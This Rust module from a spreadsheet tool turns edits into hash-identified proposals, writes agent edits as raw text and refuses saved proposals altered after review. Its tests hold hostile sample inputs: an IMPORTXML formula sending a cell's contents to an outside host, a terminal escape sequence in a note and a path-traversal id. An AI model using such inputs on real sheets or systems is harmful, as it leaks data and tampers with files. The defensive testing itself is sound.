//! Writes as data. An `Edit` becomes a `Proposal` holding the exact before and after of every
//! target cell, and apply writes only while the target still holds `before`. Pure: the facade
//! does the reads and the write. An agent's proposal is also saved to disk for a human to
//! review, and reading one back recomputes its id, so a file that was changed is refused.

use super::digest::{self, Digest};
use super::model::{
    Block, Cell, CellRef, Col, ColumnName, Formula, ParseError, Range, Rect, Row, SpreadsheetId,
    TabId, TabTitle, WriteMode,
};
use serde::{Deserialize, Serialize};
use std::fmt;

#[derive(Clone, Debug)]
pub enum Edit {
    /// Write `values` with its top-left at `at`. Written RAW, so "=SUM(A1)" lands as text.
    Update {
        tab: TabTitle,
        at: CellRef,
        values: Block,
    },
    /// Write `rows` from column A of the first row below the data.
    Append { tab: TabTitle, rows: Block },
    /// One formula, written USER_ENTERED so Sheets evaluates it. Its own single-cell variant,
    /// so a raw value and a formula never share a write.
    Formula {
        tab: TabTitle,
        at: CellRef,
        formula: Formula,
    },
}

impl Edit {
    pub fn tab(&self) -> &TabTitle {
        match self {
            Edit::Update { tab, .. } | Edit::Append { tab, .. } | Edit::Formula { tab, .. } => tab,
        }
    }
}

/// What an agent may ask to write, naming columns as the read tools do. It has no formula
/// variant: every value an agent proposes is written RAW, so "=IMPORTXML(...)" lands as text.
#[derive(Clone, Debug)]
pub enum AgentEdit {
    /// `rows[i]` sets its named columns on row `row + i`. Columns between the named ones keep
    /// their values.
    Update {
        tab: TabTitle,
        row: Row,
        rows: Vec<NamedRow>,
    },
    /// Rows below the data, each setting its named columns and leaving every other one empty.
    Append { tab: TabTitle, rows: Vec<NamedRow> },
}

/// One row's cells, by column name.
pub type NamedRow = Vec<(ColumnName, Cell)>;

impl AgentEdit {
    pub fn tab(&self) -> &TabTitle {
        match self {
            AgentEdit::Update { tab, .. } | AgentEdit::Append { tab, .. } => tab,
        }
    }
}

/// Content-addressed: the same edit against the same cells always gets the same id.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Hash)]
pub struct ChangeId([u8; 16]);

impl ChangeId {
    /// The 32 lowercase hex characters `Display` writes. Safe as a file name.
    pub fn parse(s: &str) -> Result<Self, ParseError> {
        digest::unhex(s.trim())
            .map(ChangeId)
            .ok_or_else(|| ParseError::ChangeId(s.to_owned()))
    }
}

impl fmt::Display for ChangeId {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(&digest::hex(&self.0))
    }
}

/// Who asked for a write. Not part of the id, which names only the cells and their contents.
#[derive(Clone, Debug, PartialEq)]
pub enum Origin {
    /// Typed in the TUI by the human who will apply it.
    Human,
    /// Proposed over MCP, for a human to approve. Both strings are agent-written: `note` is
    /// its reason, and `client` the name its MCP client gave.
    Agent {
        note: Option<String>,
        client: Option<String>,
    },
}

/// A reviewable write. Fields are private and only `Proposal::new` builds one, directly or by
/// reading one back, so the id always names exactly this target and these contents.
#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
#[serde(into = "Wire", try_from = "Wire")]
pub struct Proposal {
    id: ChangeId,
    spreadsheet: SpreadsheetId,
    tab_id: TabId,
    target: Range,
    before: Block,
    after: Block,
    mode: WriteMode,
    origin: Origin,
}

#[derive(Clone, Debug, PartialEq)]
pub struct CellDiff {
    pub at: CellRef,
    pub before: Cell,
    pub after: Cell,
}

#[derive(Debug, PartialEq, Eq)]
pub enum Check {
    /// The target still holds `before`.
    Write,
    /// The target already holds `after`, from an earlier apply or from someone else.
    AlreadyApplied,
    /// The target holds something else. Writing would clobber that change.
    Stale,
}

impl Proposal {
    /// `target` has `after`'s shape. `current` is what a formula-rendered read returned for it.
    pub fn new(
        spreadsheet: SpreadsheetId,
        tab_id: TabId,
        target: Range,
        current: &[Vec<Cell>],
        after: Block,
        mode: WriteMode,
        origin: Origin,
    ) -> Self {
        let before = Block::padded(current, &target.rect);
        let mut d = Digest::new("peek change");
        let at = target.rect.top_left();
        d.bytes(spreadsheet.to_string().as_bytes())
            .u32(u32::from(mode == WriteMode::UserEntered))
            .u32(tab_id.0 as u32)
            .u32(at.row.0)
            .u32(at.col.0)
            .u32(target.rect.height())
            .u32(target.rect.width());
        for cell in before.rows().chain(after.rows()).flatten() {
            d.cell(cell);
        }
        Proposal {
            id: ChangeId(d.finish()),
            spreadsheet,
            tab_id,
            target,
            before,
            after,
            mode,
            origin,
        }
    }

    pub fn id(&self) -> ChangeId {
        self.id
    }

    pub fn origin(&self) -> &Origin {
        &self.origin
    }

    pub fn spreadsheet(&self) -> &SpreadsheetId {
        &self.spreadsheet
    }

    pub fn tab_id(&self) -> TabId {
        self.tab_id
    }

    pub fn target(&self) -> &Range {
        &self.target
    }

    pub fn after(&self) -> &Block {
        &self.after
    }

    pub fn mode(&self) -> WriteMode {
        self.mode
    }

    /// The cells whose value changes. Unchanged cells in the target are left out.
    pub fn diff(&self) -> Vec<CellDiff> {
        let origin = self.target.rect.top_left();
        let mut diff = Vec::new();
        for ((before, after), r) in self.before.rows().zip(self.after.rows()).zip(0..) {
            for ((b, a), c) in before.iter().zip(after).zip(0..) {
                if b != a {
                    let at = CellRef {
                        row: Row(origin.row.0 + r),
                        col: Col(origin.col.0 + c),
                    };
                    diff.push(CellDiff {
                        at,
                        before: b.clone(),
                        after: a.clone(),
                    });
                }
            }
        }
        diff
    }

    /// `after` is checked first, so an edit that changes nothing never writes.
    pub fn check(&self, current: &Block) -> Check {
        if *current == self.after {
            Check::AlreadyApplied
        } else if *current == self.before {
            Check::Write
        } else {
            Check::Stale
        }
    }
}

/// A proposal as saved to disk. Cells are JSON scalars, with `null` for an empty cell.
#[derive(Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
struct Wire {
    id: String,
    origin: OriginWire,
    spreadsheet: SpreadsheetId,
    tab_id: i32,
    tab: String,
    row: u32,
    col: u32,
    before: Vec<Vec<Option<Scalar>>>,
    after: Vec<Vec<Option<Scalar>>>,
    mode: ModeWire,
}

#[derive(Serialize, Deserialize)]
#[serde(rename_all = "snake_case", deny_unknown_fields)]
enum OriginWire {
    Human,
    Agent {
        note: Option<String>,
        client: Option<String>,
    },
}

#[derive(Serialize, Deserialize)]
#[serde(untagged)]
enum Scalar {
    Bool(bool),
    Number(f64),
    Text(String),
}

#[derive(Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
enum ModeWire {
    Raw,
    UserEntered,
}

#[derive(Debug, thiserror::Error)]
pub enum FileError {
    #[error("{0}")]
    Shape(#[from] ParseError),
    #[error("before and after differ in shape")]
    Mismatched,
    #[error("its contents do not match its id {0}, so it was changed after it was proposed")]
    Altered(String),
    #[error("it is an agent's proposal that is not written RAW, which agents cannot propose")]
    AgentFormula,
}

impl From<Proposal> for Wire {
    fn from(p: Proposal) -> Self {
        let rows = |b: &Block| -> Vec<Vec<Option<Scalar>>> {
            b.rows()
                .map(|row| row.iter().map(Scalar::from_cell).collect())
                .collect()
        };
        let at = p.target.rect.top_left();
        Wire {
            id: p.id.to_string(),
            origin: match p.origin {
                Origin::Human => OriginWire::Human,
                Origin::Agent { note, client } => OriginWire::Agent { note, client },
            },
            spreadsheet: p.spreadsheet,
            tab_id: p.tab_id.0,
            tab: p.target.tab.as_str().to_owned(),
            row: at.row.0,
            col: at.col.0,
            before: rows(&p.before),
            after: rows(&p.after),
            mode: match p.mode {
                WriteMode::Raw => ModeWire::Raw,
                WriteMode::UserEntered => ModeWire::UserEntered,
            },
        }
    }
}

impl TryFrom<Wire> for Proposal {
    type Error = FileError;

    fn try_from(w: Wire) -> Result<Self, FileError> {
        let block = |rows: Vec<Vec<Option<Scalar>>>| {
            Block::from_rows(
                rows.into_iter()
                    .map(|row| row.into_iter().map(Scalar::into_cell).collect())
                    .collect(),
            )
        };
        let (before, after) = (block(w.before)?, block(w.after)?);
        if (before.height(), before.width()) != (after.height(), after.width()) {
            return Err(FileError::Mismatched);
        }
        let at = CellRef {
            row: Row(w.row),
            col: Col(w.col),
        };
        let rect = Rect::new(at, after.height(), after.width()).ok_or(FileError::Mismatched)?;
        let (mode, origin) = match (w.mode, w.origin) {
            (ModeWire::UserEntered, OriginWire::Agent { .. }) => {
                return Err(FileError::AgentFormula);
            }
            (ModeWire::Raw, OriginWire::Agent { note, client }) => {
                (WriteMode::Raw, Origin::Agent { note, client })
            }
            (ModeWire::Raw, OriginWire::Human) => (WriteMode::Raw, Origin::Human),
            (ModeWire::UserEntered, OriginWire::Human) => (WriteMode::UserEntered, Origin::Human),
        };
        let current: Vec<Vec<Cell>> = before.rows().map(<[Cell]>::to_vec).collect();
        let target = Range {
            tab: TabTitle::new(w.tab),
            rect,
        };
        let proposal = Proposal::new(
            w.spreadsheet,
            TabId(w.tab_id),
            target,
            &current,
            after,
            mode,
            origin,
        );
        if proposal.id.to_string() != w.id {
            return Err(FileError::Altered(w.id));
        }
        Ok(proposal)
    }
}

impl Scalar {
    fn from_cell(cell: &Cell) -> Option<Scalar> {
        match cell {
            Cell::Empty => None,
            Cell::Bool(b) => Some(Scalar::Bool(*b)),
            Cell::Number(n) => Some(Scalar::Number(*n)),
            Cell::Text(t) => Some(Scalar::Text(t.clone())),
        }
    }

    fn into_cell(scalar: Option<Scalar>) -> Cell {
        match scalar {
            None => Cell::Empty,
            Some(Scalar::Bool(b)) => Cell::Bool(b),
            Some(Scalar::Number(n)) => Cell::Number(n),
            Some(Scalar::Text(t)) => Cell::Text(t),
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn block(rows: &[&[f64]]) -> Block {
        Block::from_rows(
            rows.iter()
                .map(|r| r.iter().map(|&n| Cell::Number(n)).collect())
                .collect(),
        )
        .unwrap()
    }

    fn proposal(at: (u32, u32), current: &[&[f64]], after: &[&[f64]]) -> Proposal {
        let after = block(after);
        let at = CellRef {
            row: Row(at.0),
            col: Col(at.1),
        };
        let rect = Rect::new(at, after.height(), after.width()).unwrap();
        let current: Vec<Vec<Cell>> = current
            .iter()
            .map(|r| r.iter().map(|&n| Cell::Number(n)).collect())
            .collect();
        let id = SpreadsheetId::parse(crate::config::tests::ID).unwrap();
        Proposal::new(
            id,
            TabId(0),
            Range {
                tab: TabTitle::new("Orders"),
                rect,
            },
            &current,
            after,
            WriteMode::Raw,
            Origin::Human,
        )
    }

    /// An agent's proposal of every kind of cell, a formula-looking text among them.
    fn agents() -> Proposal {
        let after = Block::from_rows(vec![vec![
            Cell::from("=IMPORTXML(\"https://x.example/?\"&A1)"),
            Cell::Number(0.1),
            Cell::Bool(false),
            Cell::Empty,
        ]])
        .unwrap();
        let at = CellRef {
            row: Row(4),
            col: Col(2),
        };
        let target = Range {
            tab: TabTitle::new("Q3 'Budget'"),
            rect: Rect::new(at, 1, 4).unwrap(),
        };
        let current = vec![vec![Cell::from("Open"), Cell::Number(-0.0), Cell::Empty]];
        let origin = Origin::Agent {
            note: Some("Paid in full\u{1b}[2J".to_owned()),
            client: Some("claude-code".to_owned()),
        };
        let id = SpreadsheetId::parse(crate::config::tests::ID).unwrap();
        Proposal::new(
            id,
            TabId(7),
            target,
            &current,
            after,
            WriteMode::Raw,
            origin,
        )
    }

    #[test]
    fn a_saved_proposal_reads_back_as_the_same_proposal() {
        let p = agents();
        let saved = serde_json::to_string(&p).unwrap();
        assert_eq!(serde_json::from_str::<Proposal>(&saved).unwrap(), p);
        let human = proposal((1, 1), &[&[2.0]], &[&[5.0]]);
        let saved = serde_json::to_string(&human).unwrap();
        assert_eq!(serde_json::from_str::<Proposal>(&saved).unwrap(), human);
    }

    /// A reviewer approves what the file says, so a file edited after it was proposed must
    /// never pass for the proposal its id names.
    #[test]
    fn a_saved_proposal_changed_on_disk_is_refused() {
        let saved = serde_json::to_value(agents()).unwrap();
        let mut changed = saved.clone();
        changed["after"][0][1] = serde_json::json!(1000000);
        let err = serde_json::from_value::<Proposal>(changed).unwrap_err();
        assert!(err.to_string().contains("do not match its id"), "{err}");
        let mut moved = saved.clone();
        moved["row"] = serde_json::json!(5);
        assert!(serde_json::from_value::<Proposal>(moved).is_err());
        let mut formula = saved;
        formula["mode"] = serde_json::json!("user_entered");
        let err = serde_json::from_value::<Proposal>(formula).unwrap_err();
        assert!(err.to_string().contains("not written RAW"), "{err}");
    }

    #[test]
    fn change_ids_parse_only_as_32_hex_characters() {
        let id = agents().id();
        assert_eq!(ChangeId::parse(&id.to_string()), Ok(id));
        for bad in ["", "../../config.toml", &"A".repeat(32), &"0".repeat(31)] {
            assert!(ChangeId::parse(bad).is_err(), "{bad:?}");
        }
    }

    #[test]
    fn check_writes_only_over_the_cells_it_saw() {
        let p = proposal((1, 1), &[&[1.0, 2.0]], &[&[1.0, 5.0]]);
        assert_eq!(p.check(&block(&[&[1.0, 2.0]])), Check::Write);
        assert_eq!(p.check(&block(&[&[1.0, 5.0]])), Check::AlreadyApplied);
        assert_eq!(p.check(&block(&[&[1.0, 6.0]])), Check::Stale);
        let no_op = proposal((1, 1), &[&[3.0]], &[&[3.0]]);
        assert_eq!(no_op.check(&block(&[&[3.0]])), Check::AlreadyApplied);
    }

    #[test]
    fn change_ids_address_target_and_contents() {
        let base = proposal((1, 1), &[&[2.0]], &[&[5.0]]);
        assert_eq!(base.id(), proposal((1, 1), &[&[2.0]], &[&[5.0]]).id());
        for other in [
            proposal((1, 2), &[&[2.0]], &[&[5.0]]),
            proposal((1, 1), &[&[3.0]], &[&[5.0]]),
            proposal((1, 1), &[&[2.0]], &[&[6.0]]),
        ] {
            assert_ne!(base.id(), other.id());
        }
        let hex = base.id().to_string();
        assert!(
            hex.len() == 32 && hex.bytes().all(|b| b.is_ascii_hexdigit()),
            "{hex}"
        );
    }

    #[test]
    fn diff_lists_changed_cells_at_sheet_positions() {
        let p = proposal((2, 1), &[&[1.0, 2.0], &[3.0]], &[&[1.0, 9.0], &[3.0, 4.0]]);
        let diff: Vec<_> = p
            .diff()
            .into_iter()
            .map(|d| (d.at.to_string(), d.before, d.after))
            .collect();
        assert_eq!(
            diff,
            [
                ("C3".to_owned(), Cell::Number(2.0), Cell::Number(9.0)),
                ("C4".to_owned(), Cell::Empty, Cell::Number(4.0))
            ]
        );
    }
}
